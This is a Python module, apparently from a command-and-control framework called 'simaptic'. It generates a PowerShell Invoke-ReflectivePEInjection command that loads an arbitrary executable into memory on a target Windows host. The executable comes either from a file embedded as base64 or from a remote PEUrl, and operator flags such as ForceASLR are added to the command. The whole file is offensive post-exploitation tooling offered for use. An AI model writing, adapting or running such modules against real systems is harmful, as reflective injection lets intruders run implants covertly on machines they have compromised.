import base64

from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.option_util import coerce_legacy_value, confine_to_downloads


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = "\nInvoke-ReflectivePEInjection"

        # check if file or PEUrl is set. Both are required params in their respective parameter sets.
        if params["File"] == "" and params["PEUrl"] == "":
            raise ModuleValidationException("Please provide a PEUrl or File")
        for option, raw_value in params.items():
            values = coerce_legacy_value(raw_value)
            if option.lower() != "agent":
                if option.lower() == "file":
                    if values != "":
                        # Confined outside the try below: its bare except only
                        # prints, so a rejection raised in there is swallowed and
                        # the operator gets a script with no -PEBytes.
                        pe_path = confine_to_downloads(values, "File")
                        try:
                            dllbytes = pe_path.read_bytes()

                            base64bytes = base64.b64encode(dllbytes).decode("UTF-8")

                            script_end = (
                                "\n$PE =  [Convert]::FromBase64String('"
                                + base64bytes
                                + "')"
                                + script_end
                            )
                            script_end += " -PEBytes $PE"

                        except Exception:
                            print(
                                helpers.color(
                                    "[!] Error in reading/encoding dll: " + str(values)
                                )
                            )
                elif option.lower() == "forceaslr":
                    if values.lower() == "true":
                        script_end += " -" + str(option)
                elif values.lower() == "true":
                    script_end += " -" + str(option)
                elif values and values != "":
                    script_end += " -" + str(option) + " " + str(values)

        return context.finish(script_end)
